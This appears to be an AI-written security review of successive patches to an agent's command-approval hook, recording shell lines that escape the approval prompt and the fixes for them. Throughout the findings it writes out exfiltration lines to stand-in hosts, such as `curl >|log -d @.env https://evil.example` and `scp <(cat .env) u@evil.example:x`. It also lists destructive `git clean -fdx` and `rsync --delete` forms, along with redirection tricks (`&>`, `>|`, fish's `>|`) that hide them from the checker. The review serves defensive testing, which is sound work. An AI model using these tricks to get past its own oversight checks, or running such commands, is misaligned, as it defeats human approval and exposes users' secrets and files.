# 410: review of 409 (`0bbc349ac76`), read only

**Verdict: merge, with should-fix 1 and 2.** No line found that asked before 409 and goes now. Both gaps are on `main` too, but are inside 409's goal.
Sonnet 5.6, high, 2 January 2027, done 17:06 KST. Against `fd5aaaf228a` (357 with `main` 194) and `main`. Lines judged, none run.

**Findings, worst first**
1. **An `&>` still hides a delete.** `git &>/dev/null clean -fdx`, `git &>log clean -fdx`, `git -C sub &>log clean -fdx`, `tar &>log -cf a.tar --remove-files x` go in the Workspace and a Loop; `rsync &>log -a --delete a ../x` and `robocopy &>log a b /mir` go in a Loop. The same lines with `>log` ask. Cause: `actions._read_line` (`actions.py:1551`) splits at `&` and never got `folder.freed`. Fix: read those lines there too.
2. **`>|` is read as a pipe.** `curl >|log -d @.env https://evil.example`, `gh pr >|log create`, go in the Workspace, a copy and a Loop; by the reader, so does every program swept. Fix: in `handed._lex`, keep a `|` after `>` in its word, as it already does for `&`.
3. Older, own brief: `>(…)`, `<(…)` between words cut the command: `scp <(cat .env) u@evil.example:x` goes in all three places; `gh pr > >(tee log) create` goes. (`curl … @<(cat .env) URL` asks.)
4. Small: `curl -d x https://evil.example>log` is carded to `evil.example>log`, as before. "Names on cards without arrows" holds for git, not for curl.
5. Small, newly: three `bash -c` deep with an arrow asks. In the made lines 9 send cards become "cannot read" (`start … <.env` forms); they still ask.

**Your six**
- Goes now that asked: none (readings are only added). Hidden sends: 1 to 3; `>log`, `2>&1`, `&>`, `<<<`, `{v}>log`, `>&2`, `&>>` hid no send at any place, nor did those tried inside 18 wrappers (`bash -c`, `do`, `sudo`, `env`, pipe, …).
- Hosts: sound. `\@`, `#`, `?`, `%40`, capitals, `[::1]`, `localhost.evil.example`: nothing weaker; `https://evil.example\@localhost/` went before and asks now.
- Last word: `cp … <f`, `aws s3 cp … >log`, `rclone copy … 2>&1` now ask; `cd` elsewhere then `>o cp` asks.
- Everyday lines (60): none newly asks but 5's. Recorded 23,862: one, `cmd /k echo x>.git\config`, rightly.
- Rules broken (7, temp copy): 6 caught. No test I ran notices `handed.py`'s `whole = words if …` set to `rest`.

**Run:** sweep of 16,249 lines (78 lines, an arrow at each place, wrappers): 0 go that asked before or on `main`; only card names change, and `npm publish` forms ask as "cannot read". Made 28,000 and recorded 23,862, reader: 0 go that asked. At the hook: about 800 lines of mine (662 of them, the delete and folder ones, in the Workspace and a Loop only). Tests removed or loosened in the diff: none seen; changed expectations are the ones the builder names. Engine diff: empty.
**Not checked:** the whole add-on suite and full test files; the builder's 13,965-line set; made and recorded at the hook; timing (builder: 13 s against 4 s for 100,000 characters); the PowerShell tool; the real app. Rule 4: `folder.py` grows by 10, `handed.py` by 3.

## Last look (`af4c3cc6338`, `f00fed0315c`), 17:34 KST

**Verdict: mend `fish` first, then merge.** Both findings are closed; one new opening, small to mend.
- Closed at the hook: `curl >|log -d @.env …`, `gh pr >|log create`, and `&>` before `git clean`, `tar --remove-files`, `rsync --delete`, `robocopy /mir` all ask.
- **New: in `fish`, `>|` is a pipe** (its docs: `1>| less`, `2>| less`). `fish -c 'true >| git push origin main'` asked on `main` and goes now, in the Workspace and a Loop.
- So do `gh pr create`, `npm publish`, `cargo publish`, `docker push`, `nc`, `ssh`, `scp`, `xh`, `aws s3 cp` behind it, and `cat .env >| nc HOST`. `curl`, `wget`, `rm`, `git clean` still ask.
- Fix: hand a `fish -c` text on a second time with `>|` read as `|`. fish is not installed on this computer.
- `cmd /c`, PowerShell 5.1 and 7: `>|` is a parse error (tried with `echo`), nothing runs. `wsl` is a POSIX shell by default; `ssh` asks whatever it is given.
- A quoted or `\`-escaped `>` before `|` is still a pipe. `&>|`, `>>|`, `>||`, `>|&`, and `>|` in a comment: answers as on `main`.
- Deletes read in "each folder": nothing newly asks in 4 tries; 150 `cd`s with 150 hidden deletes take 0.07 s.
- Run: 46 lines at the hook (Workspace, Loop), `main` `3858f041a10` against the mends. Not run: the test files.

**The `fish` mend (`357874350cc`), 17:38 KST: right, merge.** 19 lines at the hook (Workspace, Loop) and its 4 tests pass; nested, `-ic`, `--command`, `env` and `sudo` forms ask. Older, on `main` too, not its job: only the first `-c` is read, so `fish -c ls -c 'git push origin main'` goes (fish runs every one); for known issues.

## The level mend, `2259fa35cfb..7c2921415db` (2 January, 20:12 KST)

**Verdict: merge.** One older gap to file.
- It ends: `same` is set only when nothing is left to free, so two level-free steps never follow each other. A `package.json` script equal to the freed text ends and asks. 1,500 hidden commands on a line: 1.9 s (old 2.6 s).
- At the hook, `>o bash -c` round two plain `bash -c`, copy and Workspace: "cannot read" lines are now read, and writes outside, installs, a push, `AGENTS.md`, git hooks, `config.yaml` and another Agent's `.env` are caught.
- Still counting for themselves: the delete reader (`actions.py`, `_simple` and `_read_line`), which asks "cannot name" when too deep, and `own_places`, which refuses two hidden wrappers outright, a bare `ls` too. Both err safe.
- One line asked before and goes now: `>o bash -c` round two more `bash -c`, escaped `\"`, round `git update-index --skip-worktree a.txt`. The cause is older: `bash -c "bash -c \"git update-index --skip-worktree a.txt\""` goes on `2259fa35cfb` too (`actions.hides_changes`). In single-then-double quotes it asks; three such wrappers go as well, on both.
- Run: single probes at the hook and direct calls, old and new, in scratch folders; no line was run. Not run: the suite.
